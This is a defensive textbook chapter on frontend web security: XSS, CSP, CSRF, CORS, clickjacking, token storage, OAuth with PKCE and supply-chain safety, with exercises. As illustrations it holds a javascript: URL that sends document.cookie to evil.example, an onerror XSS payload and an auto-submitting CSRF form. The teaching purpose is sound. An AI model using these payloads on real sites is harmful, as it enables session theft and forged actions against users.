# Frontend Security

:::goals
- Build a simple threat model for a web app: what you protect, from whom, and where the trust boundaries are
- Understand the three kinds of XSS and how React helps (and where it does not)
- Write a Content Security Policy with nonces, and roll it out safely
- Stop CSRF with SameSite cookies and tokens, and explain CORS correctly
- Block clickjacking with `frame-ancestors`
- Choose where to keep tokens: localStorage, memory, httpOnly cookies, or a BFF
- Explain OAuth 2.0 / OpenID Connect with PKCE for single-page apps, step by step
- Protect your supply chain and keep secrets out of the bundle
:::

Security is not a feature you add at the end. It is a set of habits baked into the architecture
from day one. This chapter is about the browser side: the code you ship to the user's machine,
the cookies and tokens it holds, and the headers that tell the browser how to protect it.

## Threat Modelling for Frontends

:::eli10 Guarding a house
Before you buy locks, you ask three questions. What is valuable in the house? (Jewels, the
family photos.) Who might want it? (A burglar, a nosy neighbour.) How could they get in? (The
front door, a window, a fake delivery person.) Then you put the strongest locks on the easiest
ways in. A threat model is exactly that list, written down for your app.
:::

A **threat model** answers four questions (this framing comes from Adam Shostack's work):

1. What are we building? (Draw the data flow.)
2. What can go wrong?
3. What are we going to do about it?
4. Did we do a good job?

For a frontend, the **assets** are usually: the user's session (cookies, tokens), personal data
shown on screen, actions the user can trigger (payments, deletes), and the integrity of the
code itself (nobody should be able to change what your JavaScript does).

The **trust boundaries** are the places where data crosses from "somebody else controls this"
to "we trust this".

```mermaid
flowchart LR
  U["User browser"] -->|"HTTPS"| CDN["CDN with static JS"]
  U -->|"API calls with cookie or token"| API["API or BFF"]
  U -->|"third-party script"| TP["Analytics, chat widget"]
  API --> DB["Database"]
  API --> IDP["Identity provider"]
  ATT["Attacker site"] -.->|"tries to send requests as user"| API
  ATT -.->|"tries to frame your page"| U
```

Every arrow is a question: can someone read this? change this? pretend to be someone else here?
A common checklist is **STRIDE**: Spoofing, Tampering, Repudiation, Information disclosure,
Denial of service, Elevation of privilege.

:::concept The frontend is never a security boundary
Anything running in the browser is controlled by the user. They can open DevTools, edit your
JavaScript, replay requests with `curl`, and remove the "disabled" attribute from a button.
So **every** permission check must also happen on the server. Frontend checks are for user
experience (hiding a button you cannot use), never for protection.
:::

:::tip Write it down
Keep a one-page threat model next to your Architecture Decision Records (chapter 1). Revisit
it whenever you add a new third-party script, a new auth flow, or a new place where user
content is rendered.
:::

## Cross-Site Scripting (XSS)

:::eli10 The poisoned note
Imagine a class notice board where anyone can pin a note. A naughty kid pins a note that says
"Teacher: read this out loud and then give me everyone's lunch money." If the teacher reads
every note out loud **and obeys it**, the kid wins. XSS is when your page "reads out loud"
(runs) text that an attacker wrote, as if it were your own code.
:::

XSS means an attacker gets their JavaScript to run **inside your origin**. Once that happens,
the script can do anything your own code can: read the page, call your APIs with the user's
cookies, steal tokens from `localStorage`, change what the user sees.

### The three types

| Type      | Where the payload lives                    | Example                                  |
|-----------|--------------------------------------------|------------------------------------------|
| Stored    | Saved in your database                     | A comment containing a `<script>` tag    |
| Reflected | In the request, echoed back by the server  | `?q=<script>...` printed on search page  |
| DOM-based | Never touches the server; JS writes it     | `location.hash` written into `innerHTML` |

```js
// DOM-based XSS: the classic mistake
const name = new URLSearchParams(location.search).get('name');
document.getElementById('greet').innerHTML = `Hello ${name}`;
// URL: ?name=<img src=x onerror=alert(document.cookie)>
// → the onerror handler runs attacker code
```

### What React does for you

React escapes every string you put in JSX. Text becomes a text node, never HTML.

```jsx
function Comment({ text }) {
  return <p>{text}</p>;
}
// text = '<img src=x onerror=alert(1)>'
// → renders the literal characters, nothing executes
```

That covers most cases. But there are well-known holes where React cannot help:

```jsx
// 1. dangerouslySetInnerHTML — you asked for raw HTML, you got it
<div dangerouslySetInnerHTML={{ __html: userBio }} />

// 2. URLs with the javascript: scheme
<a href={user.website}>Website</a>
// user.website = "javascript:fetch('https://evil.example?c='+document.cookie)"

// 3. Spreading untrusted objects into props
<div {...userControlledProps} />   // could include dangerouslySetInnerHTML

// 4. Direct DOM access in effects or refs
useEffect(() => { ref.current.innerHTML = html; }, [html]);

// 5. Server-rendered JSON embedded in a script tag without escaping
// <script>window.__STATE__ = ${JSON.stringify(state)}</script>
// a value containing "</script><script>..." breaks out
```

:::note Version note on javascript: URLs
React 16.9 started warning about `javascript:` URLs in `href`, and React 19 blocks them in
the attributes it controls by replacing them with a safe stub. Treat this as a safety net,
not a strategy: validate URLs yourself, because the same value may be used elsewhere (in a
`window.open` call, a native app, an email template).
:::

### Fixing the holes

```ts
// safeUrl.ts — allow only http(s) and mailto links
const ALLOWED = new Set(['http:', 'https:', 'mailto:']);

export function safeUrl(raw: string): string | undefined {
  try {
    const url = new URL(raw, window.location.origin);
    return ALLOWED.has(url.protocol) ? url.href : undefined;
  } catch {
    return undefined;
  }
}

// usage
<a href={safeUrl(user.website)} rel="noopener noreferrer" target="_blank">Website</a>
```

When you really must render HTML (a CMS, a rich-text editor), **sanitize** it with a
battle-tested library such as DOMPurify. Never write your own regex sanitizer.

```tsx
import DOMPurify from 'dompurify';

function RichText({ html }: { html: string }) {
  const clean = DOMPurify.sanitize(html, {
    USE_PROFILES: { html: true },      // no SVG / MathML
    FORBID_ATTR: ['style'],
  });
  return <div dangerouslySetInnerHTML={{ __html: clean }} />;
}
```

For embedding server state into HTML, escape `<` so the string cannot close the script tag:

```js
const safeJson = JSON.stringify(state).replace(/</g, '\\u003c');
// <script>window.__STATE__ = ${safeJson}</script>
```

:::concept Trusted Types
Trusted Types is a browser feature (Chromium-based browsers; Firefox and Safari added support
in 2025-era releases, check current status) that turns dangerous sinks like `innerHTML` into
type errors. With the CSP directive `require-trusted-types-for 'script'`, assigning a plain
string to `innerHTML` throws. Only values produced by a named **policy** (for example one that
calls DOMPurify) are accepted. This shrinks your "places XSS can happen" from the whole
codebase to a few audited policy functions.

```js
const policy = trustedTypes.createPolicy('sanitize', {
  createHTML: (input) => DOMPurify.sanitize(input),
});
el.innerHTML = policy.createHTML(userHtml); // allowed
el.innerHTML = userHtml;                     // TypeError under enforcement
```
:::

:::warning Sanitize where you render, not only where you store
Data can arrive from many paths (imports, admin tools, old records). Sanitizing only on input
leaves gaps. Sanitize at the rendering sink, and escape for the right context (HTML text,
HTML attribute, URL, JavaScript string, CSS are all different contexts).
:::

:::tip Lint for it
Turn on `react/no-danger` from eslint-plugin-react and require a code-owner review for any
file that uses `dangerouslySetInnerHTML`. Make the dangerous thing loud.
:::

## Content Security Policy (CSP)

:::eli10 A guest list at the door
A party has a bouncer with a guest list. Even if a stranger sneaks a fake invitation under
the door, the bouncer checks the list and says "not on the list, you can't come in." CSP is
a guest list for scripts, styles and connections. Even if an attacker injects a script tag,
the browser refuses to run it because it is not on the list.
:::

CSP is an HTTP response header. It tells the browser which sources are allowed for each type
of resource. It is your **second line of defence**: escaping stops injection, CSP stops the
injected code from running.

Old-style CSPs used long allow-lists of domains. These are easy to bypass (any JSONP endpoint
or old Angular copy on an allowed CDN becomes a gadget). The modern recommendation is a
**strict CSP** based on nonces or hashes:

```text
Content-Security-Policy:
  script-src 'nonce-R4nd0mV4lu3' 'strict-dynamic' https: 'unsafe-inline';
  object-src 'none';
  base-uri 'none';
  frame-ancestors 'self';
  report-to csp-endpoint
```

How to read it:

- `'nonce-R4nd0mV4lu3'` — only `<script nonce="R4nd0mV4lu3">` tags run. The nonce is a fresh
  random value **for every response**, so an attacker cannot guess it.
- `'strict-dynamic'` — scripts loaded by a trusted script are trusted too (so your bundler's
  dynamic `import()` chunks work).
- `https: 'unsafe-inline'` — ignored by modern browsers when a nonce and `strict-dynamic` are
  present. They are only a fallback for very old browsers.
- `object-src 'none'` and `base-uri 'none'` close two classic bypasses.

### Nonce example with Next.js middleware

```ts
// middleware.ts (Next.js 15; in Next.js 16: proxy.ts exporting `proxy`)
import { NextResponse, type NextRequest } from 'next/server';

export function middleware(request: NextRequest) {
  const nonce = Buffer.from(crypto.randomUUID()).toString('base64');
  const csp = [
    `default-src 'self'`,
    `script-src 'self' 'nonce-${nonce}' 'strict-dynamic'`,
    `style-src 'self' 'nonce-${nonce}'`,
    `img-src 'self' blob: data:`,
    `connect-src 'self' https://api.example.com`,
    `object-src 'none'`,
    `base-uri 'none'`,
    `frame-ancestors 'none'`,
    `upgrade-insecure-requests`,
  ].join('; ');

  const headers = new Headers(request.headers);
  headers.set('x-nonce', nonce);               // readable by server components
  headers.set('Content-Security-Policy', csp);

  const response = NextResponse.next({ request: { headers } });
  response.headers.set('Content-Security-Policy', csp);
  return response;
}
```

Next.js reads the nonce from the request's CSP header and attaches it to its own framework
scripts. Your own `<Script>` tags can read it with `(await headers()).get('x-nonce')`.

:::warning Nonces and static caching do not mix
A nonce must change on every response. That means the HTML must be rendered per request: a
fully static, CDN-cached HTML page cannot use a nonce. For static sites use **hash-based** CSP
(`'sha256-...'` of each inline script) instead, which build tools can generate.
:::

### Rolling it out safely

1. Ship `Content-Security-Policy-Report-Only` first. Nothing is blocked; violations are reported.
2. Collect reports (via `report-to` / `report-uri`) for a week or two. Fix your own violations,
   decide on third-party scripts.
3. Switch to the enforcing header. Keep reporting on.

:::tip Test your policy
Google's CSP Evaluator and the browser console both explain why a policy is weak or why a
resource was blocked. Add a CSP header check to your end-to-end tests so a refactor cannot
silently remove it.
:::

## Cross-Site Request Forgery (CSRF)

:::eli10 The forged permission slip
Your school trusts any permission slip that comes in your backpack. A sneaky kid slips a
fake slip into your backpack saying "please let this kid skip class." You carry it in
without knowing. CSRF is when another website makes **your browser** carry a request to your
bank, and the browser helpfully attaches your login cookie.
:::

The attack works because browsers attach cookies to requests based on the **destination**,
not the page that started the request:

```html
<!-- on evil.example -->
<form action="https://bank.example/transfer" method="POST">
  <input type="hidden" name="to" value="attacker" />
  <input type="hidden" name="amount" value="1000" />
</form>
<script>document.forms[0].submit()</script>
```

If the bank uses cookie sessions and nothing else, the transfer goes through.

### Defence 1: SameSite cookies

```text
Set-Cookie: session=abc123; Secure; HttpOnly; SameSite=Lax; Path=/
```

| SameSite | Cookie sent on cross-site requests?                           |
|----------|---------------------------------------------------------------|
| Strict   | Never. Even clicking a link from another site arrives logged out |
| Lax      | Only on top-level GET navigations (clicking a link)           |
| None     | Always (must also be `Secure`). Needed for real cross-site use |

Chromium-based browsers treat cookies **without** a SameSite attribute as `Lax` by default
(since 2020). Do not rely on that default: other browsers differ, and "site" means the
registrable domain (`app.example.com` and `api.example.com` are the **same site**), so a
compromised subdomain can still forge requests. Always set it explicitly.

### Defence 2: CSRF tokens

- **Synchronizer token:** the server stores a random token in the session and puts it into
  the page; every state-changing request must send it back in a header or form field.
- **Double-submit cookie:** the server sets a random token in a (non-httpOnly) cookie; the
  frontend copies it into a header. An attacker's site cannot read your cookie, so it cannot
  copy it. Use the signed variant (token bound to the session) to stop cookie-injection.

```ts
// api client: attach the CSRF token to every unsafe method
const UNSAFE = new Set(['POST', 'PUT', 'PATCH', 'DELETE']);

export async function api(path: string, init: RequestInit = {}) {
  const method = (init.method ?? 'GET').toUpperCase();
  const headers = new Headers(init.headers);
  if (UNSAFE.has(method)) {
    const token = document.cookie.match(/(?:^|; )csrf=([^;]+)/)?.[1];
    if (token) headers.set('X-CSRF-Token', decodeURIComponent(token));
  }
  return fetch(path, { ...init, method, headers, credentials: 'include' });
}
```

### Defence 3: check where the request came from

Servers can reject state-changing requests whose `Origin` header (or `Sec-Fetch-Site`
header) is not one of their own. This is cheap and works well as an extra layer.

:::concept Why JSON APIs are not automatically safe
People say "my API only accepts JSON, forms cannot send JSON, so no CSRF." Mostly true: a
cross-site `fetch` with `Content-Type: application/json` triggers a CORS preflight, which
your server will refuse. But if your server also accepts `text/plain` or form bodies and
parses them as JSON, or a framework is lenient about content type, the protection is gone.
Enforce the content type and keep SameSite plus a token.
:::

:::warning GET must never change state
`SameSite=Lax` still sends cookies on top-level GET navigations. If `GET /delete?id=5`
deletes something, an attacker only needs a link. Use POST/PUT/DELETE for changes.
:::

## CORS, Explained Correctly

:::eli10 The school only lets you take notes home if the teacher agrees
Your browser is a careful parent. Your page (from `app.example`) asks to read a letter from
another school (`api.other`). The parent says: "I'll fetch the letter, but I won't let you
read it unless the other school wrote 'app.example may read this' on the envelope." The rule
protects **you** (the user) from one website reading your private letters from another.
:::

The **Same-Origin Policy (SOP)** says a page from one origin (scheme + host + port) cannot
**read** responses from another origin. **CORS** (Cross-Origin Resource Sharing) is the way a
server **relaxes** that rule by sending headers like `Access-Control-Allow-Origin`.

The most common misunderstanding: "CORS protects my server." It does not.

- CORS is enforced by **browsers**, not servers. `curl`, Postman, and attacker scripts on a
  server ignore it completely.
- For "simple" requests (GET, or POST with form content types), the browser **sends the
  request anyway** and only blocks **your JavaScript from reading the response**. The server
  still processes it. That is why CORS does not stop CSRF.
- CORS protects **users**: it stops `evil.example` from using the victim's browser and
  cookies to read the victim's data from `bank.example`.

```mermaid
sequenceDiagram
  participant P as Page on app.example
  participant B as Browser
  participant S as api.example
  P->>B: fetch PUT /items with JSON body
  B->>S: OPTIONS preflight with Origin app.example
  S-->>B: 204 Allow-Origin app.example, Allow-Methods PUT
  B->>S: PUT /items with Origin app.example
  S-->>B: 200 with Allow-Origin app.example
  B-->>P: response is readable
```

Rules worth memorizing:

- A **preflight** (`OPTIONS`) happens for non-simple methods (PUT, DELETE, PATCH), custom
  headers (like `Authorization`), or `Content-Type: application/json`.
- With credentials (`credentials: 'include'`), the server must echo the exact origin, not `*`,
  and send `Access-Control-Allow-Credentials: true`.
- `Access-Control-Max-Age` lets the browser cache the preflight result.

```ts
// Express: a strict CORS allow-list
const allowed = new Set(['https://app.example.com', 'https://admin.example.com']);

app.use((req, res, next) => {
  const origin = req.headers.origin;
  if (origin && allowed.has(origin)) {
    res.setHeader('Access-Control-Allow-Origin', origin);
    res.setHeader('Access-Control-Allow-Credentials', 'true');
    res.setHeader('Vary', 'Origin');
  }
  if (req.method === 'OPTIONS') {
    res.setHeader('Access-Control-Allow-Methods', 'GET,POST,PUT,DELETE');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type,X-CSRF-Token');
    res.setHeader('Access-Control-Max-Age', '600');
    return res.sendStatus(204);
  }
  next();
});
```

:::warning Reflecting any origin is a real vulnerability
Code that copies `req.headers.origin` straight into `Access-Control-Allow-Origin` together
with `Allow-Credentials: true` lets **any** website read your users' private data. Always
check against an allow-list. And remember `Vary: Origin` so CDNs do not cache one origin's
answer for another.
:::

:::tip Avoid CORS entirely when you can
Serve the API from the same origin (`app.example.com/api`) through a reverse proxy, a BFF or
Next.js route handlers. No CORS, no preflights, simpler cookies.
:::

## Clickjacking

:::eli10 The invisible button
Someone puts a see-through sheet of glass over a game that says "click to win a prize". Under
the glass, exactly where you click, is the "Delete my account" button from another site. You
think you are playing; you are actually clicking the hidden button.
:::

Clickjacking loads your page in an invisible `<iframe>` on the attacker's site and tricks the
user into clicking. The fix is a header that tells the browser who may frame your page:

```text
Content-Security-Policy: frame-ancestors 'self' https://partner.example
X-Frame-Options: DENY
```

`frame-ancestors` is the modern, flexible control. `X-Frame-Options` (`DENY` or `SAMEORIGIN`)
is the legacy header; send both for older browsers. If you build micro-frontends with
iframes (chapter 8), list the shell's origin in `frame-ancestors` of each framed app.

:::warning Frame-busting JavaScript is not enough
Old tricks like `if (top !== self) top.location = self.location` can be defeated with the
iframe `sandbox` attribute. Use the header.
:::

## Where to Store Tokens

:::eli10 Where do you keep your house key?
Under the doormat (localStorage): easy for you, easy for any burglar who reaches the door.
In your pocket (memory): safe while you are out, but you lose it if you change clothes
(refresh the page). With a trusted doorman who holds it for you (httpOnly cookie or BFF):
you never touch the key, and nobody can pick your pocket.
:::

| Storage             | Readable by XSS?          | Survives refresh? | CSRF risk?       |
|---------------------|---------------------------|-------------------|------------------|
| localStorage        | Yes, trivially            | Yes               | No               |
| sessionStorage      | Yes                       | Per tab           | No               |
| JS memory variable  | Yes, while page is open   | No                | No               |
| httpOnly cookie     | No (but XSS can still use it) | Yes           | Yes, mitigate    |
| BFF session cookie  | No tokens in browser at all | Yes             | Yes, mitigate    |

Key insight: **XSS beats every option**. An attacker running code in your page can call your
API "as the user" no matter where the token lives. What storage changes is whether they can
**steal** the token and use it later, from their own machine, for as long as it is valid.

- **localStorage**: one injected script exfiltrates a long-lived token. Avoid for anything
  sensitive.
- **Memory + refresh token in httpOnly cookie**: access token lives in a closure, short-lived;
  a silent refresh call (cookie-based, SameSite) gets a new one on reload. A good SPA option.
- **httpOnly, Secure, SameSite cookie session**: tokens never visible to JS. Add CSRF defence.

### The BFF pattern

The **Backend for Frontend** is a small server you own, on the same site as your app. It runs
the OAuth flow, keeps access and refresh tokens **server-side**, and gives the browser only
an httpOnly session cookie. The browser calls the BFF; the BFF calls APIs with the token.

```mermaid
flowchart LR
  B["Browser SPA"] -->|"session cookie, same site"| BFF["BFF server"]
  BFF -->|"Bearer access token"| API1["Orders API"]
  BFF -->|"Bearer access token"| API2["Profile API"]
  BFF <-->|"OAuth code flow, refresh"| IDP["Identity provider"]
  BFF --> STORE["Token store"]
```

This is the approach the IETF draft "OAuth 2.0 for Browser-Based Applications" recommends as
the most secure option for apps that handle sensitive data. Next.js route handlers and server
actions make a BFF almost free if you already run Next.js.

:::tip A practical default
Public SPA with low-risk data: authorization code + PKCE, access token in memory, rotating
refresh tokens. Anything touching money, health or admin power: a BFF with httpOnly cookies.
:::

## OAuth 2.0 and OpenID Connect with PKCE

:::eli10 The valet key with a secret handshake
A hotel valet gets a special key that only drives the car, not opens the boot. That is OAuth:
a limited key (access token) instead of your password. PKCE adds a secret handshake: when you
ask for the key you show half of a secret, and when you collect the key you must show the
other half. A thief who overhears the first part cannot collect your key.
:::

- **OAuth 2.0** is about **authorization**: getting an access token to call an API on the
  user's behalf.
- **OpenID Connect (OIDC)** is a layer on top for **authentication**: it adds an **ID token**
  (a signed JWT that says who the user is) and a standard `userinfo` endpoint.
- **PKCE** (Proof Key for Code Exchange, RFC 7636) protects the authorization code. An SPA
  is a **public client**: it cannot keep a client secret, because everything in the bundle is
  public. PKCE replaces the secret with a one-time random value.

The **implicit flow** (token returned directly in the URL fragment) is deprecated. The OAuth
2.0 Security Best Current Practice (RFC 9700, published January 2025) and the OAuth 2.1 draft
both say: use the **authorization code flow with PKCE** for every client, including SPAs.

```mermaid
sequenceDiagram
  participant U as User
  participant A as SPA
  participant I as Identity provider
  participant R as API
  A->>A: create code_verifier and code_challenge
  A->>I: redirect to authorize with code_challenge and state
  U->>I: logs in and consents
  I->>A: redirect back with code and state
  A->>A: check state matches
  A->>I: POST token with code and code_verifier
  I->>I: hash verifier and compare to challenge
  I-->>A: access token, ID token, refresh token
  A->>R: GET data with Bearer access token
  R-->>A: protected data
```

The PKCE pieces, using the Web Crypto API:

```ts
function base64url(bytes: ArrayBuffer | Uint8Array): string {
  const arr = bytes instanceof Uint8Array ? bytes : new Uint8Array(bytes);
  return btoa(String.fromCharCode(...arr))
    .replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
}

export async function createPkce() {
  const verifier = base64url(crypto.getRandomValues(new Uint8Array(32)));
  const digest = await crypto.subtle.digest(
    'SHA-256', new TextEncoder().encode(verifier),
  );
  return { verifier, challenge: base64url(digest) };
}

export async function login() {
  const { verifier, challenge } = await createPkce();
  const state = crypto.randomUUID();
  sessionStorage.setItem('pkce_verifier', verifier);
  sessionStorage.setItem('oauth_state', state);

  const url = new URL('https://id.example.com/authorize');
  url.search = new URLSearchParams({
    response_type: 'code',
    client_id: 'my-spa',
    redirect_uri: `${location.origin}/callback`,
    scope: 'openid profile email orders:read',
    code_challenge: challenge,
    code_challenge_method: 'S256',
    state,
  }).toString();
  location.assign(url);
}
```

And the callback:

```ts
export async function handleCallback() {
  const params = new URLSearchParams(location.search);
  if (params.get('state') !== sessionStorage.getItem('oauth_state')) {
    throw new Error('State mismatch, possible CSRF on login');
  }
  const res = await fetch('https://id.example.com/token', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({
      grant_type: 'authorization_code',
      code: params.get('code')!,
      redirect_uri: `${location.origin}/callback`,
      client_id: 'my-spa',
      code_verifier: sessionStorage.getItem('pkce_verifier')!,
    }),
  });
  sessionStorage.removeItem('pkce_verifier');
  sessionStorage.removeItem('oauth_state');
  return res.json(); // { access_token, id_token, refresh_token, expires_in }
}
```

:::concept What each value is for
- `state`: random value tied to this login attempt. Stops login CSRF (an attacker logging you
  into **their** account).
- `nonce` (OIDC): put in the request, comes back inside the ID token. Stops ID-token replay.
- `code_verifier` / `code_challenge`: the challenge is `BASE64URL(SHA256(verifier))`. An
  attacker who intercepts the code (via a malicious browser extension, logs, or a referrer)
  cannot redeem it without the verifier.
- Refresh tokens for SPAs should be **rotating** (each use returns a new one and invalidates
  the old) and short-lived, so a stolen one is detected on reuse.
:::

:::warning Use a certified library
The snippets above show the moving parts. In production use a maintained library (oidc-client-ts,
the identity provider's SDK, Auth.js for Next.js) that also validates ID-token signatures,
`iss`, `aud`, `exp` and `nonce`, handles clock skew, and refreshes tokens safely across tabs.
:::

## Supply-Chain Security

:::eli10 Ingredients from strangers
You bake a cake. You did not grow the flour, sugar or eggs yourself; you trust the shops. If
one shop sells poisoned sugar, your cake is poisoned even though your recipe was perfect.
Every npm package is an ingredient from a stranger, and each one brings its own ingredients.
:::

A typical React app pulls in hundreds or thousands of transitive packages. Real attacks have
included hijacked maintainer accounts publishing malicious versions, typosquatted names
(`reqeusts` instead of `requests`), malicious `postinstall` scripts, and in 2025 self-spreading
npm worms that stole tokens from developers' machines and CI and republished infected packages.

Defences, from cheapest to strongest:

- **Commit the lockfile** and install with `npm ci` / `pnpm install --frozen-lockfile` in CI,
  so nobody silently gets a new version.
- **Audit** in CI: `npm audit --audit-level=high` or `pnpm audit`, plus tools like Socket or
  Snyk that look at behaviour (network access, install scripts), not only known CVEs.
- **Automated updates** with Dependabot or Renovate: small, frequent, reviewed bumps. Add a
  minimum release age (wait a few days before adopting a brand-new version) so malicious
  releases are usually caught and pulled first.
- **Block install scripts**: pnpm 10 no longer runs dependency lifecycle scripts by default;
  you allow specific packages with `onlyBuiltDependencies`. With npm use `--ignore-scripts`.
- **Provenance**: prefer packages published with npm provenance (signed build attestations),
  and publish your own with `npm publish --provenance` from CI.
- **Least privilege tokens** in CI: scoped, short-lived (OIDC trusted publishing), never a
  personal token with publish rights to everything.

### Subresource Integrity (SRI)

When loading a script from a CDN you do not control, pin its exact content with a hash:

```html
<script
  src="https://cdn.example.com/lib@4.2.0/lib.min.js"
  integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC"
  crossorigin="anonymous"></script>
```

If the file changes by even one byte, the browser refuses to run it. SRI does not work for
scripts that change on purpose (like many analytics loaders), which is a reason to self-host
third-party code when you can.

:::warning Third-party scripts run with full power
A tag manager or chat widget runs in your origin with the same power as your own code. Every
one you add is a supply-chain dependency you did not review. Keep a list, load them with
CSP nonces, and consider isolating risky ones in a sandboxed iframe.
:::

## Secrets Never Belong in the Bundle

:::eli10 Writing your password on a postcard
Everything in your JavaScript bundle is posted to every visitor, like a postcard: anyone who
handles it can read it. "Hiding" a secret in a postcard by writing it small does not work.
:::

Bundlers inline environment variables at build time. Anything that ends up in the bundle is
public, even if minified:

```ts
// Vite: only VITE_* variables are exposed to client code
const apiUrl = import.meta.env.VITE_API_URL;       // fine, public by design

// Next.js: only NEXT_PUBLIC_* variables reach the browser
const key = process.env.NEXT_PUBLIC_MAPS_KEY;       // public, so restrict it by domain
const secret = process.env.STRIPE_SECRET_KEY;       // server only; undefined in browser
```

Rules:

- Private keys (payment secret keys, database URLs, signing keys) live **only** on the server.
  The browser asks your server to do the privileged action.
- "Public" keys (maps, analytics) must be restricted on the provider side (allowed referrers,
  quotas), because anyone can copy them.
- In Next.js, mark server modules with `import 'server-only'` so an accidental client import
  fails the build.
- Run secret scanning (GitHub secret scanning, gitleaks) on the repository and on built
  artifacts. Remember source maps (chapter 14): upload them privately to your error tracker
  instead of serving them publicly if they reveal internals.

## Security Headers Checklist

| Header                         | Typical value                                   | Protects against            |
|--------------------------------|-------------------------------------------------|-----------------------------|
| Content-Security-Policy        | strict nonce policy, `frame-ancestors`          | XSS, clickjacking           |
| Strict-Transport-Security      | `max-age=63072000; includeSubDomains; preload`  | HTTPS downgrade             |
| X-Content-Type-Options         | `nosniff`                                       | MIME sniffing attacks       |
| Referrer-Policy                | `strict-origin-when-cross-origin`               | URL leakage                 |
| Permissions-Policy             | `camera=(), geolocation=(), microphone=()`      | Feature abuse               |
| X-Frame-Options                | `DENY` (legacy, keep for old browsers)          | Clickjacking                |
| Cross-Origin-Opener-Policy     | `same-origin`                                   | Cross-window attacks        |
| Cross-Origin-Resource-Policy   | `same-origin` or `same-site`                    | Cross-origin reads          |
| Set-Cookie flags               | `Secure; HttpOnly; SameSite=Lax`                | Theft, CSRF                 |

```js
// next.config.js: static security headers for every route
const securityHeaders = [
  { key: 'Strict-Transport-Security',
    value: 'max-age=63072000; includeSubDomains; preload' },
  { key: 'X-Content-Type-Options', value: 'nosniff' },
  { key: 'Referrer-Policy', value: 'strict-origin-when-cross-origin' },
  { key: 'Permissions-Policy', value: 'camera=(), microphone=(), geolocation=()' },
  { key: 'X-Frame-Options', value: 'DENY' },
];

module.exports = {
  async headers() {
    return [{ source: '/:path*', headers: securityHeaders }];
  },
};
```

:::note X-XSS-Protection is obsolete
The old `X-XSS-Protection` header controlled a browser XSS filter that has been removed from
modern browsers (and could itself introduce leaks). Do not rely on it; use CSP. If you send
it at all, send `0`.
:::

## Practice

:::question Q1. React escapes JSX output. Name four ways XSS can still happen in a React app.
**Answer:** (1) `dangerouslySetInnerHTML` with unsanitized HTML. (2) User-controlled URLs in
`href`/`src`, such as `javascript:` URLs (React 19 blocks them in its own attributes, but the
value can leak elsewhere). (3) Direct DOM writes in effects or refs (`innerHTML`,
`insertAdjacentHTML`, `document.write`). (4) Spreading untrusted objects as props. (5)
Server-rendered state embedded in a `<script>` without escaping `<`. (6) Third-party
scripts or libraries that write HTML themselves.
:::

:::question Q2. Does CORS protect your API from attackers? Explain.
**Answer:** No. CORS is enforced by browsers to protect **users**: it stops a malicious site
from reading responses using the victim's browser and cookies. Attackers using `curl` or a
server ignore CORS. For simple requests the browser even sends the request; it only hides
the response from JavaScript. APIs need their own authentication, authorization, rate limits
and CSRF defences.
:::

:::question Q3. Why is the OAuth implicit flow deprecated for SPAs, and what replaces it?
**Answer:** The implicit flow returns the access token in the URL fragment, where it can leak
through browser history, referrers, logs and extensions, and there is no way to bind the
token to the client that asked for it. The replacement is the authorization code flow with
PKCE: the code is useless without the one-time `code_verifier` that only the real client
knows. RFC 9700 (OAuth 2.0 Security BCP) and the OAuth 2.1 draft require it.
:::

:::question Q4. You store a JWT in an httpOnly cookie. Are you now safe from XSS?
**Answer:** No. An attacker's script cannot **read** the cookie, so it cannot steal the token
for later use. But while it runs in your page it can still make authenticated requests (the
browser attaches the cookie). httpOnly reduces the blast radius; it does not prevent XSS.
You still need output escaping, sanitization and CSP. And cookies bring CSRF risk, so add
SameSite and a CSRF token.
:::

:::question Q5. What does `'strict-dynamic'` do in a CSP and why is it useful with bundlers?
**Answer:** It tells the browser to trust any script that is loaded by an already-trusted
(nonce- or hash-approved) script. Bundlers load chunks dynamically with `import()`, and those
chunk `<script>` tags do not carry your nonce. With `'strict-dynamic'`, chunks loaded by the
trusted entry script run, while scripts injected by an attacker (not loaded by trusted code)
are still blocked. It also makes the browser ignore host allow-lists, which are easy to bypass.
:::

:::question Q6. `app.example.com` and `api.example.com` — same origin? Same site? Why does it matter?
**Answer:** Different **origins** (host differs), so CORS applies between them. But the
**same site** (same registrable domain `example.com`), so `SameSite=Lax/Strict` cookies are
sent between them. This means SameSite does not protect you from a compromised or
user-controlled subdomain such as `blog.example.com`; you still want CSRF tokens or Origin
checks.
:::

:::question Q7. What will happen with this code when the user types `<b>hi</b>`?
```jsx
const [v, setV] = useState('');
return (
  <>
    <input value={v} onChange={(e) => setV(e.target.value)} />
    <p>{v}</p>
  </>
);
```
**Answer:** The paragraph shows the literal text `<b>hi</b>`, not bold text. React creates a
text node, so HTML in the string is never parsed. This is the default escaping that prevents
most XSS in React.
:::

:::question Q8. A teammate puts the Stripe secret key in `VITE_STRIPE_SECRET` "because we minify". What is wrong?
**Answer:** Every `VITE_*` variable is inlined into the client bundle as plain text. Minifying
does not hide strings; anyone can search the downloaded JS. The secret key must live on a
server, which performs the payment call. The browser should only ever see the publishable
key. The leaked key must be rotated immediately and the repository history checked.
:::

:::exercise Build a safe link component
Create `<SafeLink href>` that renders an `<a>` only for `http:`, `https:` and `mailto:` URLs,
adds `rel="noopener noreferrer"` for external links that open in a new tab, and renders plain
text for anything else.

**Solution**

```tsx
import type { AnchorHTMLAttributes, ReactNode } from 'react';

const ALLOWED = new Set(['http:', 'https:', 'mailto:']);

type Props = Omit<AnchorHTMLAttributes<HTMLAnchorElement>, 'href'> & {
  href: string;
  children: ReactNode;
};

export function SafeLink({ href, children, target, rel, ...rest }: Props) {
  let url: URL | null = null;
  try {
    url = new URL(href, window.location.origin);
  } catch {
    url = null;
  }
  if (!url || !ALLOWED.has(url.protocol)) {
    return <span>{children}</span>;
  }
  const external = url.origin !== window.location.origin;
  const safeRel = external && target === '_blank'
    ? ['noopener', 'noreferrer', rel].filter(Boolean).join(' ')
    : rel;
  return (
    <a href={url.href} target={target} rel={safeRel} {...rest}>
      {children}
    </a>
  );
}
```

Why it works: parsing with `URL` normalizes tricks like `JaVaScRiPt:` or leading spaces, and
the protocol allow-list rejects anything unknown. `noopener` stops the new page from
controlling `window.opener`.
:::

:::exercise Write a CSRF-aware fetch wrapper with origin checks on the server
